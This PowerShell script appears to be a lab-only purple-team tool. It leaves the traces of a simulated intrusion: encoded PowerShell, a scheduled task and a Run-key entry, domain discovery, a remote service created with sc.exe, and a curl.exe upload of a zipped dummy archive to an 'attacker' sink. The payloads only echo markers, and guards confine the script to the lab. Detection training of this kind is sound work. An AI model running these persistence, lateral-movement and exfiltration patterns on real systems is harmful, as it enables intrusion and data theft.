<#
.SYNOPSIS
    PRO-02 : Capstone engagement - trace-only simulation of a multi-stage incident (SIM-2028-001).

.DESCRIPTION
    DEFENSIVE TRAINING TOOL. LAB ONLY.
    Each stage leaves the TELEMETRY of an attacker step, using built-in Windows commands only.
    Nothing here steals credentials, exploits anything, evades a control, or carries a payload.
    Every action carries a marker:  PRO02-SIM-<EngagementId>-<Stage>-<UTC>
    Every action is written to a ground-truth file that the investigator does NOT see until scoring.

    Stages (run each on the host named, in order):
      S1  WS02  encoded PowerShell that only prints the marker          (T1059.001)
      S2  WS02  scheduled task + HKCU Run value, both only echo marker  (T1053.005, T1547.001)
      S3  WS02  discovery burst: whoami, net group, nltest, ipconfig    (T1033, T1069.002, T1482, T1016)
      S4  WS02  remote service on -TargetHost, binPath only echoes      (T1021.002, T1569.002)
                run as an account that is local admin on the target (lab: CORP\hd.ops)
      S5  WS01  three dummy files + Compress-Archive in C:\Users\Public (T1074.001, T1560.001)
      S6  WS01  curl.exe POST of the dummy archive to the lab sink      (T1048.003)
      Cleanup   run on BOTH hosts; removes task, Run value, service, staging folder

    Left out on purpose: credential theft (no LSASS access, no ticket requests for cracking).
    The lateral movement stage uses an account the operator already holds, by agreement in the RoE annex.

    Safety guards (the script stops when one fails):
      - -AuthorizationId is mandatory and is written to every ground-truth row
      - the computer must be joined to corp.internal
      - the computer name must be WS01 or WS02 (and -TargetHost must be WS01)
      - -SinkUrl must point into 10.10.99.0/24 (the isolated attacker segment)
      - the authorization window (-NotBefore / -NotAfter, UTC) must contain the current time

    Reads  : nothing sensitive. Writes : C:\ProgramData\PRO-02\sim-groundtruth.csv, C:\Users\Public\PRO02-SIM\*,
             one scheduled task, one HKCU Run value, one service on the target host. All removed by -Stage Cleanup.

    NOT EXECUTED by the author. Read it, then run it in the lab with a snapshot taken first.

.PARAMETER Stage
    S1, S2, S3, S4, S5, S6 or Cleanup.

.PARAMETER AuthorizationId
    The written authorization that covers this run, for example AUTH-2028-01-A1.

.PARAMETER EngagementId
    Engagement ID used inside the marker. Default CORP-2028-01.

.PARAMETER TargetHost
    Host for the remote service in S4 (and its removal in Cleanup). Default WS01.

.PARAMETER SinkUrl
    Upload URL of the lab sink (L2-05-lab-sink.py on Kali, https mode). Default https://10.10.99.5/v1/up

.PARAMETER NotBefore
    Start of the authorized window, UTC. Default 2028-02-01T07:00:00Z.

.PARAMETER NotAfter
    End of the authorized window, UTC. Default 2028-02-01T10:00:00Z.

.EXAMPLE
    # On WS02, signed in as CORP\s.rahimi, normal (non-elevated) PowerShell:
    .\PRO-02-Invoke-IncidentSimulation.ps1 -Stage S1 -AuthorizationId AUTH-2028-01-A1

.EXAMPLE
    # On WS02, in a PowerShell started as CORP\hd.ops (runas /user:CORP\hd.ops powershell.exe):
    .\PRO-02-Invoke-IncidentSimulation.ps1 -Stage S4 -AuthorizationId AUTH-2028-01-A1 -TargetHost WS01

.EXAMPLE
    # On WS01, PowerShell started as CORP\hd.ops:
    .\PRO-02-Invoke-IncidentSimulation.ps1 -Stage S6 -AuthorizationId AUTH-2028-01-A1 -SinkUrl https://10.10.99.5/v1/up

.EXAMPLE
    # After scoring, on WS02 and then on WS01 (elevated):
    .\PRO-02-Invoke-IncidentSimulation.ps1 -Stage Cleanup -AuthorizationId AUTH-2028-01-A1

.NOTES
    Confirm a stage worked: Get-Content C:\ProgramData\PRO-02\sim-groundtruth.csv | Select-Object -Last 3
    Exit codes: 0 stage done, 1 stage failed, 2 safety guard refused.
#>
[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)]
    [ValidateSet('S1', 'S2', 'S3', 'S4', 'S5', 'S6', 'Cleanup')]
    [string]$Stage,

    [Parameter(Mandatory = $true)]
    [ValidatePattern('^AUTH-\d{4}-[A-Z0-9]+(-A\d+)?$')]
    [string]$AuthorizationId,

    [ValidatePattern('^[A-Z]{2,6}-\d{4}-\d{2,5}$')]
    [string]$EngagementId = 'CORP-2028-01',

    [string]$TargetHost = 'WS01',

    [string]$SinkUrl = 'https://10.10.99.5/v1/up',

    [datetime]$NotBefore = [datetime]::Parse('2028-02-01T07:00:00Z').ToUniversalTime(),

    [datetime]$NotAfter = [datetime]::Parse('2028-02-01T10:00:00Z').ToUniversalTime()
)

Set-StrictMode -Version 2.0
$ErrorActionPreference = 'Stop'

$AllowedDomain = 'corp.internal'
$AllowedHosts  = @('WS01', 'WS02')
$GroundTruth   = 'C:\ProgramData\PRO-02\sim-groundtruth.csv'
$StageDir      = 'C:\Users\Public\PRO02-SIM'
$TaskName      = 'PRO02-SIM-Updater'
$RunValueName  = 'PRO02SimUpdater'
$ServiceName   = 'PRO02SimSvc'

function Stop-Refused {
    param([string]$Reason)
    Write-Warning "REFUSED: $Reason"
    exit 2
}

function Get-UtcStamp {
    return [datetime]::UtcNow.ToString('yyyyMMddTHHmmssZ')
}

function New-Marker {
    param([string]$StageName)
    return ('PRO02-SIM-{0}-{1}-{2}' -f $EngagementId, $StageName, (Get-UtcStamp))
}

function Write-GroundTruth {
    param(
        [string]$StageName,
        [string]$Action,
        [string]$Marker,
        [string]$Technique,
        [string]$Detail
    )
    $dir = Split-Path -Parent $GroundTruth
    if (-not (Test-Path -LiteralPath $dir)) {
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
    }
    $row = [pscustomobject]@{
        utc           = [datetime]::UtcNow.ToString('yyyy-MM-ddTHH:mm:ssZ')
        authorization = $AuthorizationId
        engagement    = $EngagementId
        stage         = $StageName
        host          = $env:COMPUTERNAME
        user          = ('{0}\{1}' -f $env:USERDOMAIN, $env:USERNAME)
        pid           = $PID
        technique     = $Technique
        action        = $Action
        marker        = $Marker
        detail        = $Detail
    }
    $row | Export-Csv -LiteralPath $GroundTruth -Append -NoTypeInformation -Encoding UTF8
    Write-Host ('[{0}] {1} {2} {3}' -f $row.utc, $StageName, $Technique, $Action)
}

# ---------- safety guards ----------
$cs = Get-CimInstance -ClassName Win32_ComputerSystem
if (-not $cs.PartOfDomain -or $cs.Domain -ne $AllowedDomain) {
    Stop-Refused "this computer is not joined to $AllowedDomain. The simulation runs only in the lab."
}
if ($AllowedHosts -notcontains $env:COMPUTERNAME) {
    Stop-Refused "computer $($env:COMPUTERNAME) is not in the allowed list ($($AllowedHosts -join ', '))."
}
if ($TargetHost -ne 'WS01') {
    Stop-Refused "TargetHost '$TargetHost' is outside the authorized scope (only WS01)."
}
$sinkUri = $null
if (-not [uri]::TryCreate($SinkUrl, [urikind]::Absolute, [ref]$sinkUri)) {
    Stop-Refused "SinkUrl '$SinkUrl' is not a valid URL."
}
if ($sinkUri.Host -notmatch '^10\.10\.99\.\d{1,3}$') {
    Stop-Refused "SinkUrl host '$($sinkUri.Host)' is not inside 10.10.99.0/24. No data leaves the lab."
}
$now = [datetime]::UtcNow
if ($now -lt $NotBefore.ToUniversalTime() -or $now -gt $NotAfter.ToUniversalTime()) {
    Stop-Refused ("current time {0:u} is outside the authorized window {1:u} - {2:u}." -f $now, $NotBefore.ToUniversalTime(), $NotAfter.ToUniversalTime())
}

# ---------- stages ----------
try {
    switch ($Stage) {

        'S1' {
            # Encoded PowerShell that only prints the marker. Telemetry: Sysmon 1, 4688, 4104.
            $marker  = New-Marker 'S1'
            $inner   = "Write-Output '$marker'"
            $encoded = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($inner))
            & powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand $encoded | Out-Null
            Write-GroundTruth 'S1' 'encoded PowerShell child process' $marker 'T1059.001' "decoded: $inner"
        }

        'S2' {
            # Persistence traces. Both only echo the marker. Telemetry: 4698, Sysmon 1 (schtasks), Sysmon 13.
            $marker = New-Marker 'S2'
            $taskCmd = "cmd.exe /c echo $marker"
            & schtasks.exe /Create /TN $TaskName /TR $taskCmd /SC ONLOGON /F | Out-Null
            Write-GroundTruth 'S2' 'scheduled task created' $marker 'T1053.005' "task: $TaskName ; action: $taskCmd"

            $runKey = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
            $runCmd = "powershell.exe -NoProfile -WindowStyle Hidden -Command `"Write-Output '$marker'`""
            New-ItemProperty -Path $runKey -Name $RunValueName -Value $runCmd -PropertyType String -Force | Out-Null
            Write-GroundTruth 'S2' 'HKCU Run value created' $marker 'T1547.001' "value: $RunValueName"
        }

        'S3' {
            # Discovery burst with built-in tools. Telemetry: Sysmon 1 / 4688 for each tool.
            $marker = New-Marker 'S3'
            & whoami.exe /all | Out-Null
            Write-GroundTruth 'S3' 'whoami /all' $marker 'T1033' 'no output kept'
            & net.exe group 'Domain Admins' /domain | Out-Null
            Write-GroundTruth 'S3' 'net group "Domain Admins" /domain' $marker 'T1069.002' 'no output kept'
            & nltest.exe /domain_trusts | Out-Null
            Write-GroundTruth 'S3' 'nltest /domain_trusts' $marker 'T1482' 'no output kept'
            & ipconfig.exe /all | Out-Null
            Write-GroundTruth 'S3' 'ipconfig /all' $marker 'T1016' 'no output kept'
            & net.exe view "\\$TargetHost" | Out-Null
            Write-GroundTruth 'S3' "net view \\$TargetHost" $marker 'T1135' 'no output kept'
        }

        'S4' {
            # Remote service on the target. binPath only echoes the marker, so the service start fails
            # with error 1053 after writing nothing. The trace (4624 type 3, 4697, 7045, Sysmon 13) is the point.
            # Run this stage in a session of an account that is local admin on the target (lab: CORP\hd.ops).
            $marker  = New-Marker 'S4'
            $binPath = "cmd.exe /c echo $marker"
            & sc.exe "\\$TargetHost" create $ServiceName binPath= $binPath start= demand | Out-Null
            if ($LASTEXITCODE -ne 0) { throw "sc.exe create failed with exit code $LASTEXITCODE (is this account local admin on $TargetHost?)" }
            Write-GroundTruth 'S4' "remote service created on $TargetHost" $marker 'T1021.002' "service: $ServiceName ; binPath: $binPath"
            & sc.exe "\\$TargetHost" start $ServiceName | Out-Null
            Write-GroundTruth 'S4' "remote service start attempted on $TargetHost" $marker 'T1569.002' "sc start exit code $LASTEXITCODE (1053 is expected)"
        }

        'S5' {
            # Staging: three dummy files with marker text only, then one archive. Telemetry: Sysmon 11, Sysmon 1, 4104.
            $marker = New-Marker 'S5'
            if (-not (Test-Path -LiteralPath $StageDir)) { New-Item -ItemType Directory -Path $StageDir -Force | Out-Null }
            1..3 | ForEach-Object {
                $file = Join-Path $StageDir ("dummy-finance-{0:d2}.txt" -f $_)
                # 40,000 lines of marker text: big enough to see in network data, contains no real data.
                $line = "$marker DUMMY DATA - NOT REAL - line"
                $sb = New-Object System.Text.StringBuilder
                1..40000 | ForEach-Object { [void]$sb.AppendLine("$line $_") }
                Set-Content -LiteralPath $file -Value $sb.ToString() -Encoding ASCII
            }
            Write-GroundTruth 'S5' 'three dummy files created' $marker 'T1074.001' "folder: $StageDir"
            $zip = Join-Path $StageDir 'backup-q4.zip'
            Compress-Archive -Path (Join-Path $StageDir 'dummy-finance-*.txt') -DestinationPath $zip -Force
            $hash = (Get-FileHash -LiteralPath $zip -Algorithm SHA256).Hash
            $size = (Get-Item -LiteralPath $zip).Length
            Write-GroundTruth 'S5' 'archive created' $marker 'T1560.001' "file: $zip ; bytes: $size ; sha256: $hash"
        }

        'S6' {
            # Upload of the dummy archive to the lab sink. -k because the sink uses a self-signed certificate.
            # Telemetry: Sysmon 1 (curl.exe command line), Sysmon 3, Zeek conn.log / ssl.log on so01.
            $marker = New-Marker 'S6'
            $zip = Join-Path $StageDir 'backup-q4.zip'
            if (-not (Test-Path -LiteralPath $zip)) { throw "archive $zip not found. Run stage S5 on this host first." }
            & curl.exe -k -s -o NUL -H "X-Lab-Marker: $marker" --data-binary "@$zip" $SinkUrl
            Write-GroundTruth 'S6' 'curl.exe upload of dummy archive' $marker 'T1048.003' "url: $SinkUrl ; curl exit code $LASTEXITCODE"
        }

        'Cleanup' {
            $marker = New-Marker 'CLEANUP'
            & schtasks.exe /Delete /TN $TaskName /F 2>$null | Out-Null
            Write-GroundTruth 'Cleanup' 'scheduled task removed (if present)' $marker '-' "task: $TaskName"
            Remove-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name $RunValueName -ErrorAction SilentlyContinue
            Write-GroundTruth 'Cleanup' 'HKCU Run value removed (if present, for the CURRENT user only)' $marker '-' "value: $RunValueName"
            & sc.exe "\\$TargetHost" delete $ServiceName 2>$null | Out-Null
            Write-GroundTruth 'Cleanup' "remote service removed on $TargetHost (if present)" $marker '-' "service: $ServiceName"
            if (Test-Path -LiteralPath $StageDir) { Remove-Item -LiteralPath $StageDir -Recurse -Force }
            Write-GroundTruth 'Cleanup' 'staging folder removed (if present)' $marker '-' "folder: $StageDir"
            Write-Host 'Cleanup done. The ground-truth file is kept on purpose: it is evidence for the report.'
            Write-Host 'The HKCU Run value belongs to the user who ran S2. Run Cleanup once as that user.'
        }
    }
    exit 0
}
catch {
    Write-Warning ("Stage {0} failed: {1}" -f $Stage, $_.Exception.Message)
    try { Write-GroundTruth $Stage 'STAGE FAILED' '-' '-' $_.Exception.Message } catch { }
    exit 1
}
